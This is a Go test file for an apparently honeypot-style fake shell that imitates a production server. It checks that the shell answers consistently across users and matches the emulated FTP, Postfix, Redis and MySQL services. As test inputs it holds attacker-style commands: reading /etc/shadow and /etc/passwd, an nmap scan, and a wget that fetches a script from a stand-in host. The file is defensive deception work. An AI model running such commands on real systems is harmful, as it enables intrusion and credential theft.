package persona

import (
	"strings"
	"testing"
)

func TestEveryKnownCommandIsAnswered(t *testing.T) {
	sh := Shell{Hostname: "srv-prod-01", Username: "deploy"}
	for _, cmd := range KnownCommands() {
		out, _ := sh.Respond(cmd + " /etc/passwd")
		if strings.Contains(out, "command not found") {
			t.Errorf("%s is listed as known but answers %q", cmd, out)
		}
	}
	if out, quit := sh.Respond("nmap -sS 10.0.0.0/8"); out != "nmap: command not found\n" || quit {
		t.Errorf("unknown command: %q, quit=%v", out, quit)
	}
}

func TestTheSameHostForEveryUser(t *testing.T) {
	root := Shell{Hostname: "srv-prod-01", Username: "root"}
	user := Shell{Hostname: "srv-prod-01", Username: "deploy"}
	for _, cmd := range []string{"hostname", "uname -a", "cat /etc/passwd", "cat /etc/hostname", "uptime"} {
		a, _ := root.Respond(cmd)
		b, _ := user.Respond(cmd)
		if a != b {
			t.Errorf("%q differs by user: %q vs %q", cmd, a, b)
		}
	}
	for cmd, want := range map[string][2]string{
		"whoami": {"root\n", "deploy\n"},
		"pwd":    {"/root\n", "/home/deploy\n"},
	} {
		a, _ := root.Respond(cmd)
		b, _ := user.Respond(cmd)
		if a != want[0] || b != want[1] {
			t.Errorf("%s: %q, %q; want %q, %q", cmd, a, b, want[0], want[1])
		}
	}
	if !strings.HasPrefix(root.Prompt(), "root@srv-prod-01:") || !strings.HasPrefix(user.Prompt(), "deploy@srv-prod-01:") {
		t.Errorf("prompts: %q, %q", root.Prompt(), user.Prompt())
	}
}

func TestDefaultsAndQuitting(t *testing.T) {
	var sh Shell
	if p := sh.Prompt(); p != "user@srv:~$ " {
		t.Errorf("zero-value prompt %q", p)
	}
	for _, q := range []string{"exit", "logout", "quit"} {
		if _, quit := sh.Respond(q); !quit {
			t.Errorf("%s does not end the session", q)
		}
	}
	if out, quit := sh.Respond("   "); out != "" || quit {
		t.Errorf("blank line: %q %v", out, quit)
	}
	if out, _ := sh.Respond("cat /etc/shadow"); !strings.Contains(out, "Permission denied") {
		t.Errorf("shadow: %q", out)
	}
	if out, _ := sh.Respond("wget http://198.51.100.7/x.sh"); !strings.Contains(out, "unable to resolve") {
		t.Errorf("wget fetched something: %q", out)
	}
}

// TestHomeEntriesAgreeWithLs: FTP's LIST and the shell's ls describe one
// directory, or the disagreement is the fingerprint.
func TestHomeEntriesAgreeWithLs(t *testing.T) {
	out, _ := Shell{Username: "deploy"}.Respond("ls")
	var names []string
	for _, e := range HomeEntries() {
		names = append(names, e.Name)
		if e.Dir != (e.Content == "") {
			t.Errorf("%s: dir=%v but content %q", e.Name, e.Dir, e.Content)
		}
		if !e.Dir && e.Size != int64(len(e.Content)) {
			t.Errorf("%s: size %d, content %d bytes", e.Name, e.Size, len(e.Content))
		}
	}
	if got := strings.Fields(out); strings.Join(got, ",") != strings.Join(names, ",") {
		t.Errorf("ls says %v; HomeEntries says %v", got, names)
	}
}

func TestLocalUsersAgreeWithPasswd(t *testing.T) {
	out, _ := Shell{}.Respond("cat /etc/passwd")
	var names []string
	for _, line := range strings.Split(strings.TrimSpace(out), "\n") {
		name, _, _ := strings.Cut(line, ":")
		names = append(names, name)
	}
	if got := LocalUsers(); strings.Join(got, ",") != strings.Join(names, ",") || len(got) < 5 {
		t.Errorf("LocalUsers %v, passwd %v", got, names)
	}
}

// The users the packages behind the emulators create (vsftpd, Postfix,
// Redis, MySQL) are on the host, as they would be wherever those services
// are installed. Samba runs as root and creates none.
func TestServiceUsersArePresent(t *testing.T) {
	out, _ := Shell{}.Respond("cat /etc/passwd")
	for _, want := range []string{
		"ftp:x:110:116:ftp daemon,,,:/srv/ftp:/usr/sbin/nologin",
		"postfix:x:111:117::/var/spool/postfix:/usr/sbin/nologin",
		"redis:x:112:118::/var/lib/redis:/usr/sbin/nologin",
		"mysql:x:113:119:MySQL Server,,,:/nonexistent:/bin/false",
	} {
		if !strings.Contains(out, want+"\n") {
			t.Errorf("passwd lacks %q", want)
		}
	}
}
